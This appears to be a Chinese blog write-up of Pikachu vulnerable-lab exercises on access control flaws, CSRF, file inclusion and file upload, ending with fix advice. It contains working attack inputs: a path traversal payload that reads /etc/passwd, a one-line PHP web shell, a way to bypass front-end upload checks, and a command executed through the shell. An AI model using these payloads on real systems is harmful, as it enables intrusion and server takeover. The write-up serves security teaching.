---
title: Pikachu 通关（二）：越权、CSRF 与文件类漏洞
date: 2026-12-05 21:00:00
updated: 2026-12-05 21:00:00
categories:
  - 网络渗透
tags:
  - pikachu
  - 靶场
  - 越权
  - CSRF
  - 文件包含
  - 文件上传
cover: /img/cover-ripples.jpg
top_img: /img/cover-ripples.jpg
---

这一篇记录 Pikachu 的四个模块：越权、CSRF、文件包含、不安全的文件上传。四关的共同点是——**服务端相信了客户端传来的身份、参数或文件**，没有做该做的校验。

## 一、实验目的

1. 理解水平越权与垂直越权的区别。
2. 掌握 CSRF 的原理，理解 Token 为什么能防 CSRF。
3. 掌握文件包含的路径穿越（../）打法。
4. 掌握文件上传木马的上传与执行，理解前端校验为什么不可靠。

## 二、实验环境

- 靶场：Kali，Pikachu 漏洞练习平台，地址 `http://192.168.23.128/pikachu/`
- 浏览器：Windows 物理机 + Kali 本机浏览器都用到了
- 说明：在 Kali 本机浏览器里可以用 `127.0.0.1`，在 Windows 上必须用 `192.168.23.128`

## 三、越权（overpermission）

### 3.1 水平越权

用 `lucy / 123456` 登录，进入个人信息页，地址栏是 `op1_mem.php?username=lucy`。

![lucy 的个人信息](/img/overpermission-horizontal-normal.png)

把 `username` 改成 `lili` 再访问，直接看到了 lili 的手机号 `18656565545` 和邮箱。

![改成 lili 看到他人信息](/img/overpermission-horizontal-success.png)

**成因**：服务端只按 URL 里的 `username` 查信息，不校验"这个账号是不是当前登录的人"。

```php
$username = $_GET['username'];
$info = getUserInfo($username);   // 没有和当前登录者比对
```

### 3.2 垂直越权

管理员 `admin / 123456` 登录后，有"添加用户"功能，页面是 `op2_admin_edit.php`。普通用户 `pikachu / 000000` 登录后，`op2_user.php` 页面明说"您只有查看权限"。

![普通用户只有查看权限](/img/overpermission-vertical-normal.png)

退出管理员，用普通用户登录，把地址栏改成 `op2_admin_edit.php`——页面显示"hi,pikachu"和创建用户表单，普通用户进了管理员页面。

![普通用户访问管理员添加页](/img/overpermission-vertical-success.png)

**成因**：服务端只校验"是否登录"，不校验"登录者有没有管理员权限"。

```php
if (!isset($_SESSION['user'])) die('请先登录');  // 只判断登录
// 没有判断 is_admin
```

## 四、CSRF（跨站请求伪造）

### 4.1 GET 型 CSRF

用 `lucy / 123456` 登录 CSRF(GET)，点"修改个人信息"，把手机号改成 `11111111111` 提交。关键发现是：**所有参数都写在 URL 里**：

```
csrf_get_edit.php?sex=girl&phonenum=11111111111&add=test&email=test@qq.com&submit=submit
```

![带全部参数的 URL](/img/csrf-url.png)

提交后 lucy 的信息确实被改了。

![信息被修改](/img/csrf-modified.png)

**这就是 CSRF**：攻击者把这条链接发给已登录的用户，对方点一下，资料就被改了——不需要密码，也不需要对方知情。

**成因**：修改资料的请求参数全在 URL，服务端不校验请求是不是用户本人主动发起的。

```php
$phone = $_GET['phonenum'];
updateUserInfo($phone);   // 没有 token / 二次确认
```

### 4.2 Token 为什么能防 CSRF

再看 CSRF Token 模块：表单里多了个 `token` 参数，每次随机生成。

![带 token 的表单](/img/csrf-token-form.png)

攻击者没法提前猜到这个随机值，所以那条构造好的链接在这里会失效（请求返回 302 被拦）。

![请求被 302 拦截](/img/csrf-token-request.png)

一句话总结：**Token 让攻击者无法伪造一个"看起来合法"的请求**。

## 五、文件包含（fileinclude）

### 5.1 正常流程

选一个球员（kobe）提交，URL 是 `?filename=file1.php`，页面显示科比的图和介绍。

![正常包含](/img/fileinclude-normal.png)

### 5.2 读系统文件

把 `filename` 改成路径穿越，读取 `/etc/passwd`：

```
?filename=../../../../../../../etc/passwd&submit=提交
```

**注意是 7 个 `../`**——代码拼的是 `include/../../../../etc/passwd`，前面多了一层 `include/`，4 个 `../` 根本退不到根目录。

页面顶部出现了 `root:x:0:0:root:/root:/bin/bash`，读取成功。

![读到 /etc/passwd](/img/fileinclude-success.png)

**成因**：服务端把用户可控的 `filename` 直接拼进 `include()`。

```php
include('include/' . $_GET['filename']);   // 没有任何白名单或目录限制
```

## 六、不安全的文件上传（unsafeupload）

### 6.1 正常上传

页面提示"这里只允许上传图片"，传一张 png 成功，回显路径 `uploads/截图2_CSV数据预览.png`。

### 6.2 上传木马

在 Kali 终端做一个最简单的木马：

```bash
echo '<?php system($_GET["cmd"]); ?>' > ~/shell.php
```

直接传 `shell.php` 会被前端 JS 弹窗"只允许上传图片"拦下。绕过方法：浏览器设置 → 隐私与安全 → 网站设置 → JavaScript → 设为"不允许"，刷新页面后再传。

上传成功，回显路径 `uploads/shell.php`。

![木马上传成功](/img/unsafeupload-success.png)

访问这个木马并带一条命令：

```
http://127.0.0.1/pikachu/vul/unsafeupload/uploads/shell.php?cmd=whoami
```

页面显示 `www-data`，命令执行成功。

![木马执行 whoami](/img/unsafeupload-exec.png)

**成因**：只靠前端 JS 校验文件类型，服务端没做任何检查，前端一关就能传任意文件。

```php
move_uploaded_file($_FILES['file']['tmp_name'], 'uploads/' . $_FILES['file']['name']);
// 服务端没有校验后缀、内容类型
```

## 七、四个模块的共同成因

| 模块 | 被信任的东西 | 后果 |
| --- | --- | --- |
| 越权 | URL 里的 username / 登录状态 | 看别人的、干管理员的事 |
| CSRF | 浏览器自动带的登录身份 | 冒名发请求 |
| 文件包含 | filename 参数 | 读任意本地文件 |
| 文件上传 | 前端校验 + 文件名 | 上传并执行木马 |

共同点一句话：**把客户端可控的身份、参数或文件当成可信的，缺少"这个人到底是谁、这个请求到底该不该被允许"的判断。**

## 八、修复建议

- **越权**：每个涉及用户数据的请求，都要校验"当前登录者是否有权操作这个对象"；权限判断放服务端，不能只靠前端隐藏入口。
- **CSRF**：关键操作加随机 Token，并校验 Referer；敏感操作要求二次确认。
- **文件包含**：不要用原始参数拼路径，用白名单映射到固定文件；如必须拼路径，用 `realpath()` 校验结果落在允许目录内。
- **文件上传**：服务端校验文件后缀、MIME 类型和内容，重命名存储，禁止执行权限，最好放到 Web 根目录之外。
- **通用原则**：永不信任客户端传来的任何东西，所有校验都放在服务端。
